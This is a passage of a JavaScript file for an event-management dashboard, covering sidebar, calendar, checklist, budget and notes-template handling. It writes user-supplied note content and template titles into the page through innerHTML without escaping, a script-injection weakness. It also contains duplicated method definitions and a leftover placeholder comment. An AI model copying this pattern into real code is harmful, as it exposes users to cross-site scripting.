// Event Management Dashboard JavaScript

class EventDashboard {
  constructor() {
    this.currentDate = new Date();
    this.sidebarCollapsed = false;
    this.init();
  }

  init() {
    this.setupEventListeners();
    this.generateCalendar();
    this.initializeMobileHandlers();
    this.setupEventListeners();
    this.setupSidebarToggle();
    this.renderTemplates();
    this.renderDesignTemplates();
    this.renderBudgetTemplates();
    this.renderQuestionnaireTemplates();
    this.renderNotesTemplates();
    this.renderProposalsTemplates();
    this.renderContractsTemplates();
    this.renderQuotesTemplates();
    this.renderInvoicesTemplates();
    this.renderPaymentsTemplates();
    this.setupDropdownSelection();
    this.setActiveNavItem();
    this.initializeNotesData();
  }

  setupEventListeners() {
    // Sidebar toggle functionality
    const sidebarToggle = document.getElementById("sidebarToggle");
    const sidebarToggleMain = document.getElementById("sidebarToggleMain");
    const sidebar = document.getElementById("sidebar");

    if (sidebarToggle) {
      sidebarToggle.addEventListener("click", () => this.toggleSidebar());
    }

    if (sidebarToggleMain) {
      sidebarToggleMain.addEventListener("click", () =>
        this.toggleMobileSidebar()
      );
    }

    // Navigation link active state
    const navLinks = document.querySelectorAll(".sidebar .nav-link");
    navLinks.forEach((link) => {
      link.addEventListener("click", (e) => {
        e.preventDefault();
        this.setActiveNavLink(link);
      });
    });

    // Calendar navigation
    const prevBtn = document.getElementById("prevMonth");
    const nextBtn = document.getElementById("nextMonth");
    const todayBtn = document.getElementById("todayBtn");

    if (prevBtn) {
      prevBtn.addEventListener("click", () => this.previousMonth());
    }

    if (nextBtn) {
      nextBtn.addEventListener("click", () => this.nextMonth());
    }

    if (todayBtn) {
      todayBtn.addEventListener("click", () => this.goToToday());
    }

    // Logout functionality
    const logoutBtn = document.getElementById("logoutBtn");
    if (logoutBtn) {
      logoutBtn.addEventListener("click", (e) => {
        e.preventDefault();
        this.handleLogout();
      });
    }

    // Modal functionality
    const addAccessBtn = document.getElementById("addAccessBtn");
    if (addAccessBtn) {
      addAccessBtn.addEventListener("click", () => {
        this.handleAddAccess();
      });
    }

    // Checklist functionality
    const importTemplateBtn = document.getElementById("importTemplateBtn");
    if (importTemplateBtn) {
      importTemplateBtn.addEventListener("click", () => {
        this.showTemplateSelectionModal();
      });
    }

    const selectTemplateBtn = document.getElementById("selectTemplateBtn");
    if (selectTemplateBtn) {
      selectTemplateBtn.addEventListener("click", () => {
        this.handleTemplateSelection();
      });
    }

    const addChecklistBtn = document.getElementById("addChecklistBtn");
    if (addChecklistBtn) {
      addChecklistBtn.addEventListener("click", () => {
        this.showAddChecklistModal();
      });
    }

    const addChecklistSubmitBtn = document.getElementById(
      "addChecklistSubmitBtn"
    );
    if (addChecklistSubmitBtn) {
      addChecklistSubmitBtn.addEventListener("click", () => {
        this.handleAddChecklist();
      });
    }

    const addTaskSubmitBtn = document.getElementById("addTaskSubmitBtn");
    if (addTaskSubmitBtn) {
      addTaskSubmitBtn.addEventListener("click", () => {
        this.handleAddTask();
      });
    }

    // Template options
    const templateOptions = document.querySelectorAll(".template-option");
    templateOptions.forEach((option) => {
      option.addEventListener("click", () => {
        this.selectTemplate(option);
      });
    });

    // Add task buttons
    const addTaskBtns = document.querySelectorAll(".add-task-btn");
    addTaskBtns.forEach((btn) => {
      btn.addEventListener("click", () => {
        this.showAddTaskModal(btn.dataset.category);
      });
    });

    // Guest management functionality
    const addGuestBtn = document.getElementById("addGuestBtn");
    if (addGuestBtn) {
      addGuestBtn.addEventListener("click", () => {
        this.showAddGuestModal();
      });
    }

    const addGuestSubmitBtn = document.getElementById("addGuestSubmitBtn");
    if (addGuestSubmitBtn) {
      addGuestSubmitBtn.addEventListener("click", () => {
        this.handleAddGuest();
      });
    }

    const confirmDeleteBtn = document.getElementById("confirmDeleteBtn");
    if (confirmDeleteBtn) {
      confirmDeleteBtn.addEventListener("click", () => {
        this.handleDeleteGuest();
      });
    }

    // Tab functionality
    const tabButtons = document.querySelectorAll("#eventTabs .nav-link");
    tabButtons.forEach((button) => {
      button.addEventListener("click", (e) => {
        this.handleTabSwitch(e.target);
      });
    });

    // Checklist functionality
    const checkboxes = document.querySelectorAll(
      '.checklist-item input[type="checkbox"]'
    );
    checkboxes.forEach((checkbox) => {
      checkbox.addEventListener("change", (e) => {
        this.handleChecklistChange(e.target);
      });
    });

    // Design Studio functionality
    const chooseFromTemplatesBtn = document.getElementById(
      "chooseFromTemplatesBtn"
    );
    if (chooseFromTemplatesBtn) {
      chooseFromTemplatesBtn.addEventListener("click", () => {
        this.showDesignTemplateSelectionModal();
      });
    }

    const createNewStyleGuideBtn = document.getElementById(
      "createNewStyleGuideBtn"
    );
    if (createNewStyleGuideBtn) {
      createNewStyleGuideBtn.addEventListener("click", () => {
        this.showCreateStyleGuideModal();
      });
    }

    const createNewStyleGuideBtnContent = document.getElementById(
      "createNewStyleGuideBtnContent"
    );
    if (createNewStyleGuideBtnContent) {
      createNewStyleGuideBtnContent.addEventListener("click", () => {
        this.showCreateStyleGuideModal();
      });
    }

    const selectDesignTemplateBtn = document.getElementById(
      "selectDesignTemplateBtn"
    );
    if (selectDesignTemplateBtn) {
      selectDesignTemplateBtn.addEventListener("click", () => {
        this.handleDesignTemplateSelection();
      });
    }

    const createStyleGuideSubmitBtn = document.getElementById(
      "createStyleGuideSubmitBtn"
    );
    if (createStyleGuideSubmitBtn) {
      createStyleGuideSubmitBtn.addEventListener("click", () => {
        this.handleCreateStyleGuide();
      });
    }

    // Design template options
    const designTemplateOptions = document.querySelectorAll(
      ".design-template-option"
    );
    designTemplateOptions.forEach((option) => {
      option.addEventListener("click", () => {
        this.selectDesignTemplate(option);
      });
    });

    // Contacts management functionality
    const addContactBtn = document.getElementById("addContactBtn");
    if (addContactBtn) {
      addContactBtn.addEventListener("click", () => {
        this.showAddContactModal();
      });
    }

    const importContactBtn = document.getElementById("importContactBtn");
    if (importContactBtn) {
      importContactBtn.addEventListener("click", () => {
        this.showImportContactModal();
      });
    }

    // Document upload input change
    const documentFileInput = document.getElementById("documentFileInput");
    if (documentFileInput) {
      documentFileInput.addEventListener("change", (e) => {
        this.handleFileSelection(e);
      });
    }

    // Design Studio Gallery functionality
    const addImagesGalleryBtn = document.getElementById("addImagesGalleryBtn");
    if (addImagesGalleryBtn) {
      addImagesGalleryBtn.addEventListener("click", () => {
        this.showNotification("Add Images feature coming soon!", "info");
      });
    }

    const createNewStyleGuideGalleryBtn = document.getElementById(
      "createNewStyleGuideGalleryBtn"
    );
    if (createNewStyleGuideGalleryBtn) {
      createNewStyleGuideGalleryBtn.addEventListener("click", () => {
        this.showCreateStyleGuideModal();
      });
    }

    // Add Note functionality
    const addNoteSubmitBtn = document.getElementById("addNoteSubmitBtn");
    if (addNoteSubmitBtn) {
      addNoteSubmitBtn.addEventListener("click", () => {
        this.handleAddNote();
      });
    }

    // Budget template options
    const budgetTemplateOptions = document.querySelectorAll(
      ".budget-template-option"
    );
    budgetTemplateOptions.forEach((option) => {
      option.addEventListener("click", () => {
        this.selectBudgetTemplate(option);
      });
    });

    const selectBudgetTemplateBtn = document.getElementById(
      "selectBudgetTemplateBtn"
    );
    if (selectBudgetTemplateBtn) {
      selectBudgetTemplateBtn.addEventListener("click", () => {
        this.handleBudgetTemplateSelection();
      });
    }

    // Budget functionality
    const addBudgetSectionBtn = document.getElementById("addBudgetSectionBtn");
    if (addBudgetSectionBtn) {
      addBudgetSectionBtn.addEventListener("click", () => {
        this.addBudgetSection();
      });
    }

    // Add budget item buttons (+ icons)
    document.addEventListener("click", (e) => {
      if (e.target.closest(".add-budget-item-btn")) {
        const btn = e.target.closest(".add-budget-item-btn");
        const sectionId = btn.getAttribute("data-section");
        this.toggleBudgetTable(sectionId);
      }
    });

    const budgetDetailsSubmitBtn = document.getElementById(
      "budgetDetailsSubmitBtn"
    );
    if (budgetDetailsSubmitBtn) {
      budgetDetailsSubmitBtn.addEventListener("click", () => {
        this.handleBudgetDetailsSubmit();
      });
    }

    // Contacts functionality
    const contactSearch = document.getElementById("contactSearch");
    if (contactSearch) {
      contactSearch.addEventListener("input", (e) => {
        this.filterContacts(e.target.value);
      });
    }

    const categoryFilter = document.getElementById("categoryFilter");
    if (categoryFilter) {
      categoryFilter.addEventListener("change", (e) => {
        this.filterContactsByCategory(e.target.value);
      });
    }

    // Global modal cleanup event listeners
    document.addEventListener("hidden.bs.modal", () => {
      setTimeout(() => this.cleanupModalArtifacts(), 100);
    });

    // Window resize handler
    window.addEventListener("resize", () => this.handleResize());
  }
  // ...existing code...

  setupEventListeners() {
    // Sidebar toggle functionality
    const sidebarToggle = document.getElementById("sidebarToggle");
    const sidebarToggleMain = document.getElementById("sidebarToggleMain");
    const sidebar = document.getElementById("sidebar");

    if (sidebarToggle) {
      sidebarToggle.addEventListener("click", () => this.toggleSidebar());
    }

    if (sidebarToggleMain) {
      sidebarToggleMain.addEventListener("click", () =>
        this.toggleMobileSidebar()
      );
    }

    // Only handle active state for nav-tabs, not sidebar nav-link
    const tabButtons = document.querySelectorAll("#eventTabs .nav-link");
    tabButtons.forEach((button) => {
      button.addEventListener("click", (e) => {
        this.handleTabSwitch(e.target);
      });
    });

    // Calendar navigation
    const prevBtn = document.getElementById("prevMonth");
    const nextBtn = document.getElementById("nextMonth");
    const todayBtn = document.getElementById("todayBtn");

    if (prevBtn) {
      prevBtn.addEventListener("click", () => this.previousMonth());
    }

    if (nextBtn) {
      nextBtn.addEventListener("click", () => this.nextMonth());
    }

    if (todayBtn) {
      todayBtn.addEventListener("click", () => this.goToToday());
    }

    // Logout functionality
    const logoutBtn = document.getElementById("logoutBtn");
    if (logoutBtn) {
      logoutBtn.addEventListener("click", (e) => {
        e.preventDefault();
        this.handleLogout();
      });
    }

    // Modal functionality
    const addAccessBtn = document.getElementById("addAccessBtn");
    if (addAccessBtn) {
      addAccessBtn.addEventListener("click", () => {
        this.handleAddAccess();
      });
    }

    // Checklist functionality
    const importTemplateBtn = document.getElementById("importTemplateBtn");
    if (importTemplateBtn) {
      importTemplateBtn.addEventListener("click", () => {
        this.showTemplateSelectionModal();
      });
    }

    const selectTemplateBtn = document.getElementById("selectTemplateBtn");
    if (selectTemplateBtn) {
      selectTemplateBtn.addEventListener("click", () => {
        this.handleTemplateSelection();
      });
    }

    const addChecklistBtn = document.getElementById("addChecklistBtn");
    if (addChecklistBtn) {
      addChecklistBtn.addEventListener("click", () => {
        this.showAddChecklistModal();
      });
    }

    const addChecklistSubmitBtn = document.getElementById(
      "addChecklistSubmitBtn"
    );
    if (addChecklistSubmitBtn) {
      addChecklistSubmitBtn.addEventListener("click", () => {
        this.handleAddChecklist();
      });
    }

    const addTaskSubmitBtn = document.getElementById("addTaskSubmitBtn");
    if (addTaskSubmitBtn) {
      addTaskSubmitBtn.addEventListener("click", () => {
        this.handleAddTask();
      });
    }

    // Template options
    const templateOptions = document.querySelectorAll(".template-option");
    templateOptions.forEach((option) => {
      option.addEventListener("click", () => {
        this.selectTemplate(option);
      });
    });

    // Add task buttons
    const addTaskBtns = document.querySelectorAll(".add-task-btn");
    addTaskBtns.forEach((btn) => {
      btn.addEventListener("click", () => {
        this.showAddTaskModal(btn.dataset.category);
      });
    });

    // Guest management functionality
    const addGuestBtn = document.getElementById("addGuestBtn");
    if (addGuestBtn) {
      addGuestBtn.addEventListener("click", () => {
        this.showAddGuestModal();
      });
    }

    const addGuestSubmitBtn = document.getElementById("addGuestSubmitBtn");
    if (addGuestSubmitBtn) {
      addGuestSubmitBtn.addEventListener("click", () => {
        this.handleAddGuest();
      });
    }

    const confirmDeleteBtn = document.getElementById("confirmDeleteBtn");
    if (confirmDeleteBtn) {
      confirmDeleteBtn.addEventListener("click", () => {
        this.handleDeleteGuest();
      });
    }

    // Checklist functionality
    const checkboxes = document.querySelectorAll(
      '.checklist-item input[type="checkbox"]'
    );
    checkboxes.forEach((checkbox) => {
      checkbox.addEventListener("change", (e) => {
        this.handleChecklistChange(e.target);
      });
    });

    // Design Studio functionality
    const chooseFromTemplatesBtn = document.getElementById(
      "chooseFromTemplatesBtn"
    );
    if (chooseFromTemplatesBtn) {
      chooseFromTemplatesBtn.addEventListener("click", () => {
        this.showDesignTemplateSelectionModal();
      });
    }
    const chooseFromBudgetBtn = document.getElementById("chooseFromBudgetBtn");
    if (chooseFromBudgetBtn) {
      chooseFromBudgetBtn.addEventListener("click", () => {
        this.showBudgetTemplateSelectionModal();
      });
    }

    const createNewBudgetBtn = document.getElementById("createNewBudgetBtn");
    if (createNewBudgetBtn) {
      createNewBudgetBtn.addEventListener("click", () => {
        this.showCreateStyleGuideModal();
      });
    }

    const createNewStyleGuideBtn = document.getElementById(
      "createNewStyleGuideBtn"
    );
    if (createNewStyleGuideBtn) {
      createNewStyleGuideBtn.addEventListener("click", () => {
        this.showCreateStyleGuideModal();
      });
    }
    const createNewStyleGuideBtnContent = document.getElementById(
      "createNewStyleGuideBtnContent"
    );
    if (createNewStyleGuideBtnContent) {
      createNewStyleGuideBtnContent.addEventListener("click", () => {
        this.showCreateStyleGuideModal();
      });
    }

    const selectDesignTemplateBtn = document.getElementById(
      "selectDesignTemplateBtn"
    );
    if (selectDesignTemplateBtn) {
      selectDesignTemplateBtn.addEventListener("click", () => {
        this.handleDesignTemplateSelection();
      });
    }

    const createStyleGuideSubmitBtn = document.getElementById(
      "createStyleGuideSubmitBtn"
    );
    if (createStyleGuideSubmitBtn) {
      createStyleGuideSubmitBtn.addEventListener("click", () => {
        this.handleCreateStyleGuide();
      });
    }

    // Design template options
    const designTemplateOptions = document.querySelectorAll(
      ".design-template-option"
    );
    designTemplateOptions.forEach((option) => {
      option.addEventListener("click", () => {
        this.selectDesignTemplate(option);
      });
    });

    // Contacts management functionality
    const addContactBtn = document.getElementById("addContactBtn");
    if (addContactBtn) {
      addContactBtn.addEventListener("click", () => {
        this.showAddContactModal();
      });
    }

    const importContactBtn = document.getElementById("importContactBtn");
    if (importContactBtn) {
      importContactBtn.addEventListener("click", () => {
        this.showImportContactModal();
      });
    }

    // Document upload input change
    const documentFileInput = document.getElementById("documentFileInput");
    if (documentFileInput) {
      documentFileInput.addEventListener("change", (e) => {
        this.handleFileSelection(e);
      });
    }

    // Design Studio Gallery functionality
    const addImagesGalleryBtn = document.getElementById("addImagesGalleryBtn");
    if (addImagesGalleryBtn) {
      addImagesGalleryBtn.addEventListener("click", () => {
        this.showNotification("Add Images feature coming soon!", "info");
      });
    }

    const createNewStyleGuideGalleryBtn = document.getElementById(
      "createNewStyleGuideGalleryBtn"
    );
    if (createNewStyleGuideGalleryBtn) {
      createNewStyleGuideGalleryBtn.addEventListener("click", () => {
        this.showCreateStyleGuideModal();
      });
    }

    // Add Note functionality
    const addNoteSubmitBtn = document.getElementById("addNoteSubmitBtn");
    if (addNoteSubmitBtn) {
      addNoteSubmitBtn.addEventListener("click", () => {
        this.handleAddNote();
      });
    }

    // Budget template options
    const budgetTemplateOptions = document.querySelectorAll(
      ".budget-template-option"
    );
    budgetTemplateOptions.forEach((option) => {
      option.addEventListener("click", () => {
        this.selectBudgetTemplate(option);
      });
    });

    const selectBudgetTemplateBtn = document.getElementById(
      "selectBudgetTemplateBtn"
    );
    if (selectBudgetTemplateBtn) {
      selectBudgetTemplateBtn.addEventListener("click", () => {
        this.handleBudgetTemplateSelection();
      });
    }

    // Budget functionality
    const addBudgetSectionBtn = document.getElementById("addBudgetSectionBtn");
    if (addBudgetSectionBtn) {
      addBudgetSectionBtn.addEventListener("click", () => {
        this.addBudgetSection();
      });
    }

    // Add budget item buttons (+ icons)
    document.addEventListener("click", (e) => {
      if (e.target.closest(".add-budget-item-btn")) {
        const btn = e.target.closest(".add-budget-item-btn");
        const sectionId = btn.getAttribute("data-section");
        this.toggleBudgetTable(sectionId);
      }
    });

    const budgetDetailsSubmitBtn = document.getElementById(
      "budgetDetailsSubmitBtn"
    );
    if (budgetDetailsSubmitBtn) {
      budgetDetailsSubmitBtn.addEventListener("click", () => {
        this.handleBudgetDetailsSubmit();
      });
    }

    // Contacts functionality
    const contactSearch = document.getElementById("contactSearch");
    if (contactSearch) {
      contactSearch.addEventListener("input", (e) => {
        this.filterContacts(e.target.value);
      });
    }

    const categoryFilter = document.getElementById("categoryFilter");
    if (categoryFilter) {
      categoryFilter.addEventListener("change", (e) => {
        this.filterContactsByCategory(e.target.value);
      });
    }

    // Global modal cleanup event listeners
    document.addEventListener("hidden.bs.modal", () => {
      setTimeout(() => this.cleanupModalArtifacts(), 100);
    });

    // Window resize handler
    window.addEventListener("resize", () => this.handleResize());
  }
  initializeNotesData() {
    // Setup Notes tab event listeners
    const notesEventFilter = document.getElementById("notesEventFilter");
    const notesSearch = document.getElementById("notesSearch");
    const createNotesTemplateBtn = document.getElementById(
      "createNotesTemplateBtn"
    );
    const notesBudgetDetailsBtn = document.getElementById(
      "notesBudgetDetailsBtn"
    );
    const addNoteBtn = document.getElementById("addNoteBtn");
    const confirmDeleteNoteBtn = document.getElementById(
      "confirmDeleteNoteBtn"
    );
    const addAttachmentBtn = document.getElementById("addAttachmentBtn");

    if (notesEventFilter) {
      notesEventFilter.addEventListener("change", (e) => {
        this.handleNotesFilter(e.target.value);
      });
    }

    if (notesSearch) {
      notesSearch.addEventListener("input", (e) => {
        this.handleNotesSearch(e.target.value);
      });
    }

    if (createNotesTemplateBtn) {
      createNotesTemplateBtn.addEventListener("click", () => {
        this.handleCreateNotesTemplate();
      });
    }

    if (notesBudgetDetailsBtn) {
      notesBudgetDetailsBtn.addEventListener("click", () => {
        this.handleNotesBudgetDetails();
      });
    }

    if (addNoteBtn) {
      addNoteBtn.addEventListener("click", () => {
        this.handleAddNote();
      });
    }

    if (confirmDeleteNoteBtn) {
      confirmDeleteNoteBtn.addEventListener("click", () => {
        this.confirmDeleteNote();
      });
    }

    if (addAttachmentBtn) {
      addAttachmentBtn.addEventListener("click", () => {
        this.handleAddAttachment();
      });
    }

    // Setup dropdown for Notes event type
    this.setupNotesDropdown();
  }
  viewNotesTemplate(templateId) {
    this.showNotesDetailView();
  }

  editNotesTemplate(templateId) {
    this.showMessage("Edit functionality will be implemented soon", "info");
  }

  deleteNotesTemplate(templateId) {
    if (confirm("Are you sure you want to delete this notes template?")) {
      this.notesTemplates = this.notesTemplates.filter(
        (t) => t.id !== templateId
      );
      this.filteredNotesTemplates = this.filteredNotesTemplates.filter(
        (t) => t.id !== templateId
      );
      this.renderNotesTemplates();
      this.showMessage("Notes template deleted successfully!", "success");
    }
  }

  handleNotesSearch(searchTerm) {
    this.filteredNotesTemplates = this.notesTemplates.filter(
      (template) =>
        template.title.toLowerCase().includes(searchTerm.toLowerCase()) ||
        template.category.toLowerCase().includes(searchTerm.toLowerCase())
    );
    this.renderNotesTemplates();
  }

  handleNotesFilter(eventType) {
    if (eventType === "") {
      this.filteredNotesTemplates = [...this.notesTemplates];
    } else {
      this.filteredNotesTemplates = this.notesTemplates.filter(
        (template) => template.type === eventType
      );
    }
    this.renderNotesTemplates();
  }

  handleCreateNotesTemplate() {
    const eventTypeInput = document.getElementById("notesEventType");
    const titleInput = document.getElementById("notesTemplateTitle");

    if (!eventTypeInput.value || !titleInput.value.trim()) {
      this.showMessage("Please fill in all required fields", "error");
      return;
    }

    const newTemplate = {
      id: Date.now(),
      title: titleInput.value.trim(),
      type: eventTypeInput.getAttribute("data-value") || "wedding",
      category: eventTypeInput.value,
      image: this.getDefaultImage(
        eventTypeInput.getAttribute("data-value") || "wedding"
      ),
      createdDate: new Date().toLocaleDateString("en-GB"),
      eventType: eventTypeInput.value,
    };

    this.notesTemplates.push(newTemplate);
    this.filteredNotesTemplates = [...this.notesTemplates];
    this.renderNotesTemplates();

    // Reset form
    eventTypeInput.value = "";
    titleInput.value = "";

    // Close modal
    const modal = bootstrap.Modal.getInstance(
      document.getElementById("createNotesTemplateModal")
    );
    modal.hide();

    this.showMessage("Notes template created successfully!", "success");
  }

  showNotesBudgetModal(templateId) {
    // Only show on actual hover, not when clicking
    setTimeout(() => {
      const modal = new bootstrap.Modal(
        document.getElementById("notesBudgetDetailsModal")
      );
      modal.show();
    }, 500);
  }

  handleNotesBudgetDetails() {
    const titleInput = document.getElementById("notesBudgetTitle");

    if (!titleInput.value.trim()) {
      this.showMessage("Please enter a title", "error");
      return;
    }

    // Close current modal
    const modal = bootstrap.Modal.getInstance(
      document.getElementById("notesBudgetDetailsModal")
    );
    modal.hide();

    // Navigate to notes detail view
    setTimeout(() => {
      this.showNotesDetailView();
    }, 300);
  }

  showNotesDetailView() {
    // Hide the notes grid and show detail view
    const notesTab = document.getElementById("notes");
    notesTab.innerHTML = `
            <div class="notes-detail-container">
                <div class="notes-detail-header">
                    <div class="d-flex align-items-center">
                        <button class="btn btn-link p-0 me-3" onclick="templateManager.backToNotesGrid()">
                            <i class="fas fa-arrow-left"></i>
                        </button>
                        <h2 class="notes-detail-title">Notes</h2>
                    </div>
                    <div class="notes-detail-actions">
                        <button class="archived-btn" onclick="templateManager.toggleArchived()">
                            <i class="fas fa-archive"></i>
                            ${this.showArchived ? "Active" : "Archived"}
                        </button>
                        <button class="add-notes-btn" onclick="templateManager.showAddNoteModal()">
                            Add Notes
                        </button>
                    </div>
                </div>
                
                <div class="notes-list" id="notesList">
                    ${this.renderNotesList()}
                </div>
            </div>
        `;
  }
  renderNotesTemplates() {
    const notesGrid = document.getElementById("notesGrid");
    if (!notesGrid) return;

    if (this.filteredNotesTemplates.length === 0) {
      notesGrid.innerHTML = `
                <div class="text-center py-5" style="grid-column: 1/-1;">
                    <i class="fas fa-sticky-note fa-3x text-muted mb-3"></i>
                    <h4>No notes templates found</h4>
                    <p class="text-muted">Create your first notes template to get started</p>
                </div>
            `;
      return;
    }

    notesGrid.innerHTML = this.filteredNotesTemplates
      .map(
        (template) => `
            <div class="notes-card" onclick="templateManager.viewNotesTemplate(${
              template.id
            })" 
                 onmouseenter="templateManager.showNotesBudgetModal(${
                   template.id
                 })">
                <div class="notes-card-image" style="background-image: url('${
                  template.image
                }')">
                    <div class="notes-card-actions">
                        <button class="notes-action-btn" onclick="event.stopPropagation(); templateManager.editNotesTemplate(${
                          template.id
                        })" title="Edit">
                            <i class="fas fa-edit"></i>
                        </button>
                        <button class="notes-action-btn delete" onclick="event.stopPropagation(); templateManager.deleteNotesTemplate(${
                          template.id
                        })" title="Delete">
                            <i class="fas fa-trash"></i>
                        </button>
                    </div>
                </div>
                <div class="notes-card-content">
                    <div class="notes-card-badges">
                        <span class="notes-badge">Project Type</span>
                        <span class="notes-badge">${template.eventType}</span>
                        <span class="notes-badge"><i class="fas fa-heart text-danger"></i></span>
                        <span class="notes-badge"><i class="fas fa-bookmark text-warning"></i></span>
                    </div>
                    <h3 class="notes-card-title">${template.title}</h3>
                    <div class="notes-card-meta">
                        <span>${
                          template.updatedDate ? "Updated On:" : "Created On:"
                        } ${template.updatedDate || template.createdDate}</span>
                    </div>
                </div>
            </div>
        `
      )
      .join("");
  }
  renderNotesList() {
    const filteredNotes = this.notes.filter((note) =>
      this.showArchived ? note.status === "archived" : note.status === "active"
    );

    if (filteredNotes.length === 0) {
      return `
                <div class="text-center py-5">
                    <i class="fas fa-sticky-note fa-3x text-muted mb-3"></i>
                    <h4>No ${
                      this.showArchived ? "archived" : "active"
                    } notes found</h4>
                    <p class="text-muted">Add some notes to get started</p>
                </div>
            `;
    }

    return filteredNotes
      .map(
        (note) => `
            <div class="note-item">
                <div class="note-header">
                    <div class="note-author">
                        <div class="note-avatar" style="background-color: ${
                          note.avatarColor
                        }">
                            ${note.initials}
                        </div>
                        <div class="note-author-info">
                            <h6>${note.author}</h6>
                            <p class="note-date">${note.date}</p>
                        </div>
                    </div>
                    <div class="note-actions">
                        <span class="note-status ${note.status}">${
          note.status === "archived" ? "Archived" : "Active"
        }</span>
                        <button class="note-action-btn" onclick="templateManager.showAttachmentsModal(${
                          note.id
                        })" title="Attachment">
                            <i class="fas fa-paperclip"></i>
                        </button>
                        <button class="note-action-btn" onclick="templateManager.editNote(${
                          note.id
                        })" title="Edit">
                            <i class="fas fa-edit"></i>
                        </button>
                        <button class="note-action-btn delete" onclick="templateManager.showDeleteNoteModal(${
                          note.id
                        })" title="Delete">
                            <i class="fas fa-trash"></i>
                        </button>
                        <button class="note-action-btn archive" onclick="templateManager.toggleNoteArchive(${
                          note.id
                        })" title="${
          note.status === "archived" ? "Unarchive" : "Archive"
        }">
                            <i class="fas fa-${
                              note.status === "archived"
                                ? "folder-open"
                                : "archive"
                            }"></i>
                        </button>
                    </div>
                </div>
                <div class="note-content">
                    ${note.content}
                </div>
            </div>
        `
      )
      .join("");
  }

  renderNotesList() {
    const filteredNotes = this.notes.filter((note) =>
      this.showArchived ? note.status === "archived" : note.status === "active"
    );

    if (filteredNotes.length === 0) {
      return `
                <div class="text-center py-5">
                    <i class="fas fa-sticky-note fa-3x text-muted mb-3"></i>
                    <h4>No ${
                      this.showArchived ? "archived" : "active"
                    } notes found</h4>
                    <p class="text-muted">Add some notes to get started</p>
                </div>
            `;
    }

    return filteredNotes
      .map(
        (note) => `
            <div class="note-item">
                <div class="note-header">
                    <div class="note-author">
                        <div class="note-avatar" style="background-color: ${
                          note.avatarColor
                        }">
                            ${note.initials}
                        </div>
                        <div class="note-author-info">
                            <h6>${note.author}</h6>
                            <p class="note-date">${note.date}</p>
                        </div>
                    </div>
                    <div class="note-actions">
                        <span class="note-status ${note.status}">${
          note.status === "archived" ? "Archived" : "Active"
        }</span>
                        <button class="note-action-btn" onclick="templateManager.showAttachmentsModal(${
                          note.id
                        })" title="Attachment">
                            <i class="fas fa-paperclip"></i>
                        </button>
                        <button class="note-action-btn" onclick="templateManager.editNote(${
                          note.id
                        })" title="Edit">
                            <i class="fas fa-edit"></i>
                        </button>
                        <button class="note-action-btn delete" onclick="templateManager.showDeleteNoteModal(${
                          note.id
                        })" title="Delete">
                            <i class="fas fa-trash"></i>
                        </button>
                        <button class="note-action-btn archive" onclick="templateManager.toggleNoteArchive(${
                          note.id
                        })" title="${
          note.status === "archived" ? "Unarchive" : "Archive"
        }">
                            <i class="fas fa-${
                              note.status === "archived"
                                ? "folder-open"
                                : "archive"
                            }"></i>
                        </button>
                    </div>
                </div>
                <div class="note-content">
                    ${note.content}
                </div>
            </div>
        `
      )
      .join("");
  }
  backToNotesGrid() {
    const notesTab = document.getElementById("notes");
    notesTab.innerHTML = `
            <div class="template-header">
                <h2>Notes</h2>
                <div class="template-controls">
                    <div class="filter-dropdown">
                        <select id="notesEventFilter">
                            <option value="">Filter by Event</option>
                            <option value="wedding">Wedding</option>
                            <option value="birthday">Birthday Party</option>
                            <option value="corporate">Corporate Event</option>
                            <option value="baby-shower">Baby Shower</option>
                            <option value="anniversary">Anniversary</option>
                        </select>
                    </div>
                    <div class="search-box">
                        <i class="fas fa-search search-icon"></i>
                        <input type="text" placeholder="Search..." id="notesSearch">
                    </div>
                    <button class="create-template-btn" data-bs-toggle="modal" data-bs-target="#createNotesTemplateModal">
                        Create New Template
                    </button>
                </div>
            </div>
            <div class="notes-grid" id="notesGrid">
                <!-- Notes cards populated by JavaScript -->
            </div>
        `;

    // Re-initialize event listeners and render
    this.initializeNotesData();
    this.renderNotesTemplates();
  }
  toggleArchived() {
    this.showArchived = !this.showArchived;
    this.showNotesDetailView();
  }

  showAddNoteModal() {
    const modal = new bootstrap.Modal(document.getElementById("addNoteModal"));
    modal.show();
  }

  handleAddNote() {
    const noteText = document.getElementById("noteText");

    if (!noteText.value.trim()) {
      this.showMessage("Please enter note content", "error");
      return;
    }

    const newNote = {
      id: Date.now(),
      author: "John Doe",
      initials: "JD",
      date: new Date().toLocaleDateString("en-GB"),
      content: noteText.value.trim(),
      status: "active",
      avatarColor: "#22c55e",
    };

    this.notes.push(newNote);

    // Close modal
    const modal = bootstrap.Modal.getInstance(
      document.getElementById("addNoteModal")
    );
    modal.hide();

    // Show success modal
    setTimeout(() => {
      const successModal = new bootstrap.Modal(
        document.getElementById("noteSuccessModal")
      );
      successModal.show();
    }, 300);

    // Reset form
    noteText.value = "";

    // Refresh notes list
    this.showNotesDetailView();
  }

  editNote(noteId) {
    const note = this.notes.find((n) => n.id === noteId);
    if (note) {
      // Pre-fill the add note modal with existing content
      document.getElementById("noteText").value = note.content;
      document.getElementById("addNoteModalLabel").textContent = "Edit Note";
      document.getElementById("addNoteBtn").textContent = "Update";
      document.getElementById("addNoteBtn").onclick = () =>
        this.updateNote(noteId);

      const modal = new bootstrap.Modal(
        document.getElementById("addNoteModal")
      );
      modal.show();
    }
  }

  updateNote(noteId) {
    const noteText = document.getElementById("noteText");
    const note = this.notes.find((n) => n.id === noteId);

    if (!noteText.value.trim()) {
      this.showMessage("Please enter note content", "error");
      return;
    }

    if (note) {
      note.content = noteText.value.trim();
      note.date = new Date().toLocaleDateString("en-GB");
    }

    // Close modal
    const modal = bootstrap.Modal.getInstance(
      document.getElementById("addNoteModal")
    );
    modal.hide();

    // Show success modal
    setTimeout(() => {
      const successModal = new bootstrap.Modal(
        document.getElementById("updateSuccessModal")
      );
      successModal.show();
    }, 300);

    // Reset modal
    document.getElementById("addNoteModalLabel").textContent = "Add Note";
    document.getElementById("addNoteBtn").textContent = "Add";
    document.getElementById("addNoteBtn").onclick = () => this.handleAddNote();
    noteText.value = "";

    // Refresh notes list
    this.showNotesDetailView();
  }

  showDeleteNoteModal(noteId) {
    this.currentNoteId = noteId;
    const modal = new bootstrap.Modal(
      document.getElementById("deleteNoteModal")
    );
    modal.show();
  }

  confirmDeleteNote() {
    if (this.currentNoteId) {
      this.notes = this.notes.filter((n) => n.id !== this.currentNoteId);

      // Close modal
      const modal = bootstrap.Modal.getInstance(
        document.getElementById("deleteNoteModal")
      );
      modal.hide();

      // Refresh notes list
      this.showNotesDetailView();
      this.showMessage("Note deleted successfully!", "success");
